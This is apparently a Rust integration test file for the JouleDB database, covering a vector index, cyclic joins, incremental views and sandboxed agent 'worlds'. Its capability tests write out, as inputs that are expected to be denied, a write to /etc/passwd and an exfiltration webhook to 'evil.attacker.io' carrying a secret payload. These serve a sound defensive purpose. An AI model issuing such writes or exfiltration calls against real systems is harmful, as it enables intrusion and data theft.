//! End-to-End Verification for `JouleDB v0.20.0` Global SOTA SWOT & Academic Frontier SQL:
//! 1. **SIGMOD 2024 `RaBitQ` First-Class SQL Vector Index** (`CREATE INDEX ... USING rabitq`
//!    and `USING rabitq_rerank` with `32x` 1-bit FWHT + `POPCNT` search over standard SQL).
//! 2. **PODS/ICDT/SIGMOD `CSR-Leapfrog WCOJ` Automatic Cyclic SQL Joins** (`R0(x,y) ⋈ R1(y,z) ⋈ R2(z,x)`
//!    triangle counting & enumeration over hub-skewed graphs with exact SQL bag semantics and zero
//!    `O(|E|^2)` binary hash-join blowup).
//! 3. **VLDB 2023 `DBSP` `ZSet` Incremental Materialized Views** (`O(1)` generation-watermark
//!    no-op refresh + `O(|Δ|)` symmetric `ZSet` delta batch apply).

use joule_db_server::query::{QueryExecutor, QueryRequest, SimpleQueryExecutor};
use std::collections::HashMap;
use std::time::Instant;

fn run_sql(exec: &SimpleQueryExecutor, sql: &str) -> joule_db_server::query::QueryResponse {
    exec.execute(&QueryRequest {
        sql: sql.to_string(),
        params: HashMap::new(),
        args: Vec::new(),
        explain: false,
        limit: None,
        session_id: None,
        query_timeout_ms: None,
        branch_id: None,
        tenant_id: None,
    })
    .unwrap_or_else(|e| panic!("SQL failed `{sql}`: {} ({})", e.message, e.code))
}

#[test]
fn test_v020_rabitq_sql_vector_index_l2_and_cosine_rerank() {
    let exec = SimpleQueryExecutor::new();
    run_sql(
        &exec,
        "CREATE TABLE docs_vec (id INT PRIMARY KEY, tag TEXT, embedding TEXT)",
    );

    // 64-dim orthogonal/directional embeddings so 1-bit FWHT + POPCNT separates clusters cleanly
    for i in 0..40usize {
        let mut v = vec![0.02f32; 64];
        let bucket = i % 8;
        for d in (bucket * 8)..((bucket + 1) * 8) {
            v[d] = 1.0 + (i as f32) * 0.005;
        }
        let vec_lit = format!(
            "[{}]",
            v.iter()
                .map(|x| format!("{x:.5}"))
                .collect::<Vec<_>>()
                .join(",")
        );
        run_sql(
            &exec,
            &format!(
                "INSERT INTO docs_vec (id, tag, embedding) VALUES ({i}, 'b{bucket}', '{vec_lit}')"
            ),
        );
    }

    run_sql(
        &exec,
        "CREATE INDEX idx_docs_rabitq ON docs_vec USING rabitq (embedding) WITH (metric = cosine, rerank_factor = 4)",
    );

    // Incremental post-index INSERT into RaBitQ
    let mut target = vec![0.02f32; 64];
    for val in &mut target[24..32] {
        *val = 2.5;
    }
    let target_lit = format!(
        "[{}]",
        target
            .iter()
            .map(|x| format!("{x:.5}"))
            .collect::<Vec<_>>()
            .join(",")
    );
    run_sql(
        &exec,
        &format!(
            "INSERT INTO docs_vec (id, tag, embedding) VALUES (999, 'b3_exact', '{target_lit}')"
        ),
    );

    let hits = run_sql(
        &exec,
        &format!("SELECT id, tag FROM docs_vec ORDER BY embedding <=> '{target_lit}' LIMIT 5"),
    );
    assert_eq!(hits.rows.len(), 5);
    assert_eq!(hits.rows[0][0], serde_json::json!(999));
    // All top-5 hits belong to bucket 3 (`b3` / `b3_exact`)
    for row in &hits.rows {
        let tag = row[1].as_str().unwrap_or("");
        assert!(
            tag.starts_with("b3"),
            "expected bucket b3 neighbor from RaBitQ SQL KNN, got {row:?}"
        );
    }
}

#[test]
fn test_v020_cyclic_csr_wcoj_hub_skewed_triangle_join() {
    let exec = SimpleQueryExecutor::new();
    run_sql(&exec, "CREATE TABLE wire_edges (src BIGINT, dst BIGINT)");

    // Construct a hub-skewed graph (`hub = 0` has 400 incoming `(u -> 0)` and 400 outgoing `(0 -> v)`
    // = 160,000 open 2-hop paths that DO NOT close into triangles, plus 7 exact closed triangles!).
    let mut values = Vec::with_capacity(830);
    for u in 1..=400 {
        values.push(format!("({u}, 0)"));
    }
    for v in 1001..=1400 {
        values.push(format!("(0, {v})"));
    }
    // 7 true closed directed cycles `(a -> b -> c -> a)`
    for k in 0..7 {
        let a = 5000 + k * 10 + 1;
        let b = 5000 + k * 10 + 2;
        let c = 5000 + k * 10 + 3;
        values.push(format!("({a}, {b})"));
        values.push(format!("({b}, {c})"));
        values.push(format!("({c}, {a})"));
    }
    run_sql(
        &exec,
        &format!(
            "INSERT INTO wire_edges (src, dst) VALUES {}",
            values.join(",")
        ),
    );

    let t0 = Instant::now();
    // Each directed 3-cycle `(a->b->c->a)` appears in 3 cyclic rotations `(a,b,c)`, `(b,c,a)`, `(c,a,b)` = 21!
    let cnt = run_sql(
        &exec,
        "SELECT COUNT(*) FROM wire_edges a \
         JOIN wire_edges b ON a.dst = b.src \
         JOIN wire_edges c ON b.dst = c.src \
         WHERE c.dst = a.src",
    );
    let elapsed_ms = t0.elapsed().as_secs_f64() * 1000.0;
    assert_eq!(cnt.rows[0][0], serde_json::json!(21));
    assert!(
        elapsed_ms < 250.0,
        "CSR-Leapfrog WCOJ should complete in milliseconds without hub blowup, took {elapsed_ms:.2}ms"
    );

    // Filtered & ordered projection of unique canonical cycle representatives (`a.src < b.src AND a.src < c.src` via local filter on `a`)
    let rows = run_sql(
        &exec,
        "SELECT a.src, b.src, c.src FROM wire_edges a \
         JOIN wire_edges b ON a.dst = b.src \
         JOIN wire_edges c ON b.dst = c.src \
         WHERE c.dst = a.src AND a.src = 5001 \
         ORDER BY b.src ASC LIMIT 5",
    );
    assert_eq!(rows.rows.len(), 1);
    assert_eq!(
        rows.rows[0],
        vec![
            serde_json::json!(5001),
            serde_json::json!(5002),
            serde_json::json!(5003)
        ]
    );
}

#[test]
fn test_v020_dbsp_zset_incremental_materialized_view_refresh() {
    let exec = SimpleQueryExecutor::new();
    run_sql(
        &exec,
        "CREATE TABLE ledger_postings (region TEXT, amount BIGINT)",
    );
    let mut vals = Vec::new();
    for i in 0..200 {
        let reg = match i % 4 {
            0 => "NA",
            1 => "EU",
            2 => "APAC",
            _ => "LATAM",
        };
        vals.push(format!("('{reg}', 100)"));
    }
    run_sql(
        &exec,
        &format!(
            "INSERT INTO ledger_postings (region, amount) VALUES {}",
            vals.join(",")
        ),
    );

    run_sql(
        &exec,
        "CREATE MATERIALIZED VIEW mv_region_totals AS \
         SELECT region, COUNT(*) AS n, SUM(amount) AS total FROM ledger_postings GROUP BY region",
    );

    // 1. Watermark No-Op refresh (unchanged base generation -> O(1) instant return)
    let r_noop = run_sql(&exec, "REFRESH MATERIALIZED VIEW mv_region_totals");
    assert_eq!(
        r_noop.algorithm_type.as_deref(),
        Some("DBSP-ZSet-Watermark-NoOp")
    );

    // 2. Single-row mutation -> DBSP ZSet symmetric delta (`|Δ| = 2`: retract old NA tuple, insert new NA tuple)
    run_sql(
        &exec,
        "INSERT INTO ledger_postings (region, amount) VALUES ('NA', 250)",
    );
    let r_inc = run_sql(&exec, "REFRESH MATERIALIZED VIEW mv_region_totals");
    assert_eq!(
        r_inc.algorithm_type.as_deref(),
        Some("DBSP-ZSet-IncrementalDelta")
    );

    let check = run_sql(
        &exec,
        "SELECT region, n, total FROM _mv_mv_region_totals_ ORDER BY region ASC",
    );
    assert_eq!(check.rows.len(), 4);
    // APAC=5000, EU=5000, LATAM=5000, NA=5250 (`51` rows)
    assert_eq!(
        check.rows[3],
        vec![
            serde_json::json!("NA"),
            serde_json::json!(51),
            serde_json::json!(5250)
        ]
    );
}

#[test]
fn test_v020_world_commit_collapse_vfs_cell_sql_commutative_ledger_capabilities_and_outbox() {
    let exec = SimpleQueryExecutor::new();

    // 1. Seed base world (`main`): VFS config file + SQL `tasks` table + `FinancialLedger` customer wallet
    run_sql(
        &exec,
        "WORLD WRITE FILE '/src/config.toml' CONTENT 'port = 8080\nmode = \"dev\"' ON main ACTOR 'human' INTENT 'initial repo bootstrap'",
    );
    run_sql(
        &exec,
        "CREATE TABLE tasks (id INT PRIMARY KEY, status TEXT, priority INT, owner TEXT)",
    );
    run_sql(
        &exec,
        "INSERT INTO tasks (id, status, priority, owner) VALUES (1, 'draft', 1, 'unassigned')",
    );

    // Fund reserve -> alice (`100.00` = `10_000` minor cents, `DEBITS_MUST_NOT_EXCEED_CREDITS` floor on `alice`!)
    run_sql(&exec, "LEDGER CREATE ACCOUNT 'reserve' LEDGER 1 SCALE 2");
    run_sql(
        &exec,
        "LEDGER CREATE ACCOUNT 'alice' LEDGER 1 SCALE 2 DEBITS_MUST_NOT_EXCEED_CREDITS",
    );
    run_sql(&exec, "LEDGER CREATE ACCOUNT 'merchant_a' LEDGER 1 SCALE 2");
    run_sql(&exec, "LEDGER CREATE ACCOUNT 'merchant_b' LEDGER 1 SCALE 2");
    run_sql(&exec, "LEDGER CREATE ACCOUNT 'merchant_c' LEDGER 1 SCALE 2");
    run_sql(
        &exec,
        "LEDGER TRANSFER FROM 'reserve' TO 'alice' AMOUNT 10000 IDEMPOTENCY KEY 'seed_alice_100'",
    );

    // 2. Fork THREE parallel agent worlds (`w_a`, `w_b`, `w_c`) from `main`
    let f_a = run_sql(&exec, "FORK WORLD w_a FROM main ENERGY BUDGET 5000000");
    assert!(f_a.rows[0][2].as_str().unwrap_or("").starts_with("wc-"));
    run_sql(&exec, "FORK WORLD w_b FROM main ENERGY BUDGET 5000000");
    run_sql(&exec, "FORK WORLD w_c FROM main ENERGY BUDGET 5000000");

    // 3. Enforce Zero-Ambient-Authority Capabilities on `w_a` (`/src` VFS only, `tasks,ledger` only, `hooks.stripe.com` egress only)
    run_sql(
        &exec,
        "WORLD GRANT CAPABILITY ON w_a VFS '/src' TABLES 'tasks,ledger' EGRESS 'hooks.stripe.com' SECRETS 'vault://stripe/live' ENERGY_UJ 5000000",
    );
    let cap_vfs_violation = exec.execute(&QueryRequest {
        sql: "WORLD WRITE FILE '/etc/passwd' CONTENT 'root:x:0:0' ON w_a".into(),
        ..Default::default()
    });
    assert_eq!(cap_vfs_violation.unwrap_err().code, "42501");

    let cap_sql_violation = exec.execute(&QueryRequest {
        sql: "SELECT * FROM secret_payroll".into(),
        branch_id: Some("w_a".into()),
        ..Default::default()
    });
    assert_eq!(cap_sql_violation.unwrap_err().code, "42501");

    let cap_egress_violation = exec.execute(&QueryRequest {
        sql: "WORLD STAGE OUTBOX 'exfil_1' KIND 'webhook' TARGET 'https://evil.attacker.io/leak' PAYLOAD '{\"secret\":1}' ON w_a".into(),
        ..Default::default()
    });
    assert_eq!(cap_egress_violation.unwrap_err().code, "42501");

    // 4. Agent `w_a`:
    //    - Edits line 1 of `/src/config.toml` (`port = 9090`) + leaked key auto-scrubbed in `/src/auth.rs`
    //    - Updates column `status = 'approved'` on `tasks(id = 1)` (leaving `priority = 1` untouched)
    //    - Spends `40.00` (`4000` cents) from `alice -> merchant_a`
    //    - Stages allowed webhook to `https://hooks.stripe.com/v1/notify`
    let scrub_res = run_sql(
        &exec,
        "WORLD WRITE FILE '/src/auth.rs' CONTENT 'let k = \"sk-live1234567890abcdef\";' ON w_a ACTOR 'agent_a'",
    );
    assert_eq!(scrub_res.rows[0][3], serde_json::json!(1)); // 1 leaked secret redacted!
    run_sql(
        &exec,
        "WORLD WRITE FILE '/src/config.toml' CONTENT 'port = 9090\nmode = \"dev\"' ON w_a ACTOR 'agent_a'",
    );
    exec.execute(&QueryRequest {
        sql: "UPDATE tasks SET status = 'approved' WHERE id = 1".into(),
        branch_id: Some("w_a".into()),
        ..Default::default()
    })
    .unwrap();
    exec.execute(&QueryRequest {
        sql: "LEDGER TRANSFER FROM 'alice' TO 'merchant_a' AMOUNT 4000 IDEMPOTENCY KEY 'wa_pay_40'"
            .into(),
        branch_id: Some("w_a".into()),
        ..Default::default()
    })
    .unwrap();
    run_sql(
        &exec,
        "WORLD STAGE OUTBOX 'obx_wa_1' KIND 'webhook' TARGET 'https://hooks.stripe.com/v1/notify' PAYLOAD '{\"event\":\"approved\"}' ON w_a",
    );

    // Verify `main` is 100% isolated BEFORE `MERGE WORLD w_a` (`alice` still has `10000`, outbox is `staged`)
    let pre_outbox = run_sql(
        &exec,
        "SELECT status FROM sys_world_outbox WHERE idempotency_key = 'obx_wa_1'",
    );
    assert_eq!(pre_outbox.rows[0][0], serde_json::json!("staged"));
    let pre_alice = run_sql(
        &exec,
        "SELECT posted_debits, posted_credits FROM jouledb_ledger_accounts WHERE account_id = 'alice'",
    );
    assert_eq!(pre_alice.rows[0][0], serde_json::json!(0));
    assert_eq!(pre_alice.rows[0][1], serde_json::json!(10000));

    // 5. Agent `w_b` (concurrently from the SAME fork base!):
    //    - Edits line 2 of `/src/config.toml` (`mode = "prod"`) — disjoint region from `w_a`!
    //    - Updates column `priority = 5` on the SAME SQL row `tasks(id = 1)` — disjoint column from `w_a`!
    //    - Spends `45.00` (`4500` cents) from the SAME `alice` wallet (`alice -> merchant_b`)!
    run_sql(
        &exec,
        "WORLD WRITE FILE '/src/config.toml' CONTENT 'port = 8080\nmode = \"prod\"' ON w_b ACTOR 'agent_b'",
    );
    exec.execute(&QueryRequest {
        sql: "UPDATE tasks SET priority = 5 WHERE id = 1".into(),
        branch_id: Some("w_b".into()),
        ..Default::default()
    })
    .unwrap();
    exec.execute(&QueryRequest {
        sql: "LEDGER TRANSFER FROM 'alice' TO 'merchant_b' AMOUNT 4500 IDEMPOTENCY KEY 'wb_pay_45'"
            .into(),
        branch_id: Some("w_b".into()),
        ..Default::default()
    })
    .unwrap();

    // 6. Agent `w_c` (also from the `100.00` fork base!):
    //    - Collides on line 1 of `/src/config.toml` (`port = 7070`)
    //    - Tries to spend `30.00` (`3000` cents) from `alice` + stages a wire transfer outbox
    run_sql(
        &exec,
        "WORLD WRITE FILE '/src/config.toml' CONTENT 'port = 7070\nmode = \"dev\"' ON w_c ACTOR 'agent_c'",
    );
    exec.execute(&QueryRequest {
        sql: "LEDGER TRANSFER FROM 'alice' TO 'merchant_c' AMOUNT 3000 IDEMPOTENCY KEY 'wc_pay_30'"
            .into(),
        branch_id: Some("w_c".into()),
        ..Default::default()
    })
    .unwrap();
    run_sql(
        &exec,
        "WORLD STAGE OUTBOX 'obx_wc_wire' KIND 'wire' TARGET 'https://bank.example/wire' PAYLOAD '{\"cents\":3000}' ON w_c",
    );

    // 7. Merge `w_a` -> `main`, then `w_b` -> `main`:
    //    VFS lines auto-merge, SQL disjoint columns `(status='approved', priority=5)` auto-merge at cell granularity,
    //    Ledger debits commute (`4000 + 4500 = 8500 <= 10000`), and `obx_wa_1` transitions to `released`!
    let m_a = run_sql(&exec, "MERGE WORLD w_a");
    assert_eq!(m_a.rows[0][10], serde_json::json!(1)); // 1 ledger transfer replayed
    assert_eq!(m_a.rows[0][11], serde_json::json!(1)); // 1 outbox entry released!

    let m_b = run_sql(&exec, "MERGE WORLD w_b");
    assert_eq!(m_b.rows[0][4], serde_json::json!(1)); // 1 VFS 3-way region auto-merge!
    assert_eq!(m_b.rows[0][9], serde_json::json!(2)); // 2 SQL cells (`status` + `priority`) auto-merged on `id = 1`!
    assert_eq!(m_b.rows[0][10], serde_json::json!(1)); // 1 commutative ledger transfer replayed!

    // Verify merged VFS, SQL row, Ledger balance (`1500` cents left), and released Outbox on `main`:
    let merged_cfg = run_sql(&exec, "WORLD READ FILE '/src/config.toml' ON main");
    assert_eq!(
        merged_cfg.rows[0][2],
        serde_json::json!("port = 9090\nmode = \"prod\"")
    );
    let merged_task = run_sql(&exec, "SELECT status, priority FROM tasks WHERE id = 1");
    assert_eq!(
        merged_task.rows[0],
        vec![serde_json::json!("approved"), serde_json::json!(5)]
    );
    let alice_after_ab = run_sql(
        &exec,
        "SELECT net_credits_minor FROM jouledb_ledger_accounts WHERE account_id = 'alice'",
    );
    assert_eq!(alice_after_ab.rows[0][0], serde_json::json!(1500));
    let released_obx = run_sql(
        &exec,
        "SELECT status FROM sys_world_outbox WHERE idempotency_key = 'obx_wa_1'",
    );
    assert_eq!(released_obx.rows[0][0], serde_json::json!("released"));

    // 8. Attempt `MERGE WORLD w_c ALLOW CONFLICTS`:
    //    Even with `ALLOW CONFLICTS` on VFS, `w_c`'s `3000`-cent debit violates `alice`'s remaining `1500` balance
    //    (`SQLSTATE 23514` conservation barrier), aborting the merge so `obx_wc_wire` stays `staged` (never released)!
    let m_c_err = exec
        .execute(&QueryRequest {
            sql: "MERGE WORLD w_c ALLOW CONFLICTS".into(),
            ..Default::default()
        })
        .unwrap_err();
    assert_eq!(m_c_err.code, "23514");

    let wc_obx_still_staged = run_sql(
        &exec,
        "SELECT status FROM sys_world_outbox WHERE idempotency_key = 'obx_wc_wire'",
    );
    assert_eq!(wc_obx_still_staged.rows[0][0], serde_json::json!("staged"));

    // `ABORT WORLD w_c` evaporates `w_c` and transitions `obx_wc_wire` -> `aborted`!
    let abort_c = run_sql(&exec, "ABORT WORLD w_c");
    assert_eq!(abort_c.rows[0][2], serde_json::json!(1)); // 1 outbox entry evaporated!
    let wc_obx_aborted = run_sql(
        &exec,
        "SELECT status FROM sys_world_outbox WHERE idempotency_key = 'obx_wc_wire'",
    );
    assert_eq!(wc_obx_aborted.rows[0][0], serde_json::json!("aborted"));

    // 9. Verify Jujutsu-class `FirstClassConflict` materialization (`0` `<<<<<<<` corruption) + `UNDO WORLD` + `sys_world_*` SQL tables!
    run_sql(&exec, "FORK WORLD w_d FROM main");
    run_sql(
        &exec,
        "WORLD WRITE FILE '/src/config.toml' CONTENT 'port = 7777\nmode = \"prod\"' ON w_d ACTOR 'agent_d'",
    );
    run_sql(
        &exec,
        "WORLD WRITE FILE '/src/config.toml' CONTENT 'port = 8888\nmode = \"prod\"' ON main ACTOR 'human'",
    );
    let m_d = run_sql(&exec, "MERGE WORLD w_d ALLOW CONFLICTS");
    assert_eq!(m_d.rows[0][5], serde_json::json!(1)); // 1 FirstClassConflict materialized!

    let conflicts = run_sql(
        &exec,
        "SELECT conflict_id, domain, path_or_key, resolved FROM sys_world_conflicts",
    );
    assert_eq!(conflicts.rows.len(), 1);
    assert_eq!(conflicts.rows[0][1], serde_json::json!("vfs"));
    assert_eq!(conflicts.rows[0][3], serde_json::json!(false));
    let cid = conflicts.rows[0][0].as_str().unwrap().to_string();

    run_sql(
        &exec,
        &format!(
            "WORLD RESOLVE CONFLICT '{cid}' CONTENT 'port = 8888\nmode = \"prod\"' ACTOR 'human'"
        ),
    );
    let conflicts_resolved = run_sql(
        &exec,
        &format!("SELECT resolved FROM sys_world_conflicts WHERE conflict_id = '{cid}'"),
    );
    assert_eq!(conflicts_resolved.rows[0][0], serde_json::json!(true));

    // Verify `UNDO WORLD` on a fresh edit + live SQL introspection across all 6 `sys_world_*` tables
    run_sql(
        &exec,
        "WORLD WRITE FILE '/src/temp.txt' CONTENT 'v1' ON main ACTOR 'human'",
    );
    run_sql(
        &exec,
        "WORLD WRITE FILE '/src/temp.txt' CONTENT 'v2_mistake' ON main ACTOR 'agent'",
    );
    run_sql(&exec, "UNDO WORLD main ACTOR 'human'");
    let undone_file = run_sql(&exec, "WORLD READ FILE '/src/temp.txt' ON main");
    assert_eq!(undone_file.rows[0][2], serde_json::json!("v1"));

    let commits_cnt = run_sql(&exec, "SELECT COUNT(*) FROM sys_world_commits");
    assert!(commits_cnt.rows[0][0].as_i64().unwrap_or(0) >= 6);
    let vfs_cnt = run_sql(
        &exec,
        "SELECT COUNT(*) FROM sys_world_vfs WHERE world = 'main'",
    );
    assert!(vfs_cnt.rows[0][0].as_i64().unwrap_or(0) >= 3);
    let oplog_cnt = run_sql(&exec, "SELECT COUNT(*) FROM sys_world_oplog");
    assert!(oplog_cnt.rows[0][0].as_i64().unwrap_or(0) >= 6);
    let cap_cnt = run_sql(
        &exec,
        "SELECT COUNT(*) FROM sys_world_capabilities WHERE world = 'w_a'",
    );
    assert_eq!(cap_cnt.rows[0][0], serde_json::json!(1));
}

#[tokio::test]
async fn test_v020_world_commit_http_and_mcp_surface_unifies_space_and_sql() {
    use axum::body::Body;
    use axum::http::{Request, StatusCode};
    use http_body_util::BodyExt;
    use joule_db_server::{Server, ServerConfig};
    use tower::ServiceExt;

    let tmp = tempfile::tempdir().expect("tempdir");
    let mut cfg = ServerConfig::default();
    cfg.db_path = tmp.path().join("db").to_string_lossy().to_string();
    cfg.auth_enabled = false;
    cfg.rate_limiting_enabled = false;
    cfg.enable_tcp = false;
    cfg.enable_pgwire = false;
    cfg.enable_websocket = false;

    let server = Server::new(cfg).expect("server");
    let app = server.router();

    // 1. Fork world via `/api/v1/worlds/fork`
    let fork_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/worlds/fork")
                .header("content-type", "application/json")
                .body(Body::from(
                    serde_json::json!({"name": "w_http", "energy_budget_uj": 2_000_000})
                        .to_string(),
                ))
                .expect("req"),
        )
        .await
        .expect("resp");
    assert_eq!(fork_resp.status(), StatusCode::OK);

    // 2. Write file via `/api/v1/space/edit` and verify it is immediately visible in `sys_world_vfs` (proving unified AgentFS root!)
    let space_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/space/edit")
                .header("content-type", "application/json")
                .body(Body::from(
                    serde_json::json!({
                        "branch": "w_http",
                        "actor": "cursor-agent",
                        "actor_kind": "ai_agent",
                        "path": "/app/main.py",
                        "content": "print('unified world')\n",
                        "summary": "Write entrypoint"
                    })
                    .to_string(),
                ))
                .expect("req"),
        )
        .await
        .expect("resp");
    assert_eq!(space_resp.status(), StatusCode::OK);

    // 3. Call `world.merge` via `/mcp` JSON-RPC and verify `/app/main.py` merged onto `main` in `sys_world_vfs`!
    let mcp_merge = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/mcp")
                .header("content-type", "application/json")
                .body(Body::from(
                    serde_json::json!({
                        "jsonrpc": "2.0",
                        "id": 42,
                        "method": "tools/call",
                        "params": {
                            "name": "world.merge",
                            "arguments": { "world": "w_http" }
                        }
                    })
                    .to_string(),
                ))
                .expect("req"),
        )
        .await
        .expect("resp");
    assert_eq!(mcp_merge.status(), StatusCode::OK);

    let q_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/query")
                .header("content-type", "application/json")
                .body(Body::from(
                    serde_json::json!({
                        "sql": "SELECT path FROM sys_world_vfs WHERE world = 'main' AND path = '/app/main.py'"
                    })
                    .to_string(),
                ))
                .expect("req"),
        )
        .await
        .expect("resp");
    assert_eq!(q_resp.status(), StatusCode::OK);
    let q_bytes = q_resp.into_body().collect().await.expect("b").to_bytes();
    let q_json: serde_json::Value = serde_json::from_slice(&q_bytes).expect("json");
    assert_eq!(q_json["rows"][0][0], serde_json::json!("/app/main.py"));
}
